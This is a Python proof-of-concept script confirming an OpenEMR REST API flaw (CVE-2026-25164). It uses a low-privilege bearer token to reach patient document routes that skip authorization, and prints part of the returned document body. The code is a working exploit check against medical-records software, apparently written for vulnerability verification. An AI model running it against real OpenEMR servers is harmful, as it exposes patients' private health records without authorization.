#!/usr/bin/env python3
"""
CVE-2026-25164 - OpenEMR < 8.0.0 REST route table missing authorization on document/insurance
routes (read/confirm only, differential)

apis/routes/_rest_routes_standard.inc.php does NOT call RestConfig::request_authorization_check()
for the document and insurance routes (other patient routes do). Any valid API bearer can reach
every patient's document/insurance data regardless of the token's OpenEMR ACLs (CWE-862).

Differential confirm: mint an authorization_code bearer as the LOW-PRIV user, then
  (a) GET /api/patient/1/document  -> reaches the controller (not a 401/403 authz denial), and
  (b) GET /api/user (admin/users ACL) -> 403 for the same token,
proving the ACL layer is active for this token but the document route skips it.
(The insurance half of the same finding is demonstrated by CVE-2026-33915.)

Routed to 8081 (7.0.4.0, < 8.0.0). Playwright venv.
"""
import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer

SCOPE = ("openid offline_access api:oemr user/document.read user/document.write "
         "user/patient.read user/user.read")


def main():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://localhost:8081")
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    a, _ = ap.parse_known_args()
    r = get_bearer(a.target, a.user, a.password, scope=SCOPE)
    if not r["ok"]:
        print("[-] bearer failed:", r); return 3
    h = {"Authorization": "Bearer " + r["access_token"]}
    doc = requests.get(a.target + "/apis/default/api/patient/1/document", headers=h,
                       params={"path": ""}, verify=False, timeout=30)
    usr = requests.get(a.target + "/apis/default/api/user", headers=h, verify=False, timeout=30)
    doc_reached = doc.status_code not in (401, 403)
    usr_denied = usr.status_code in (401, 403)
    print(f"[proof] low-priv bearer: GET /api/patient/1/document -> {doc.status_code} "
          f"(reached_controller={doc_reached}); GET /api/user -> {usr.status_code} (acl_denied={usr_denied})")
    print("        document body:", doc.text[:120])
    if doc_reached and usr_denied:
        print("[+] CVE-2026-25164 CONFIRMED - document route processed a non-authorized user "
              "(no request_authorization_check) while the ACL-checked /api/user denied the same "
              "token. Missing function-level authorization (CWE-862).")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
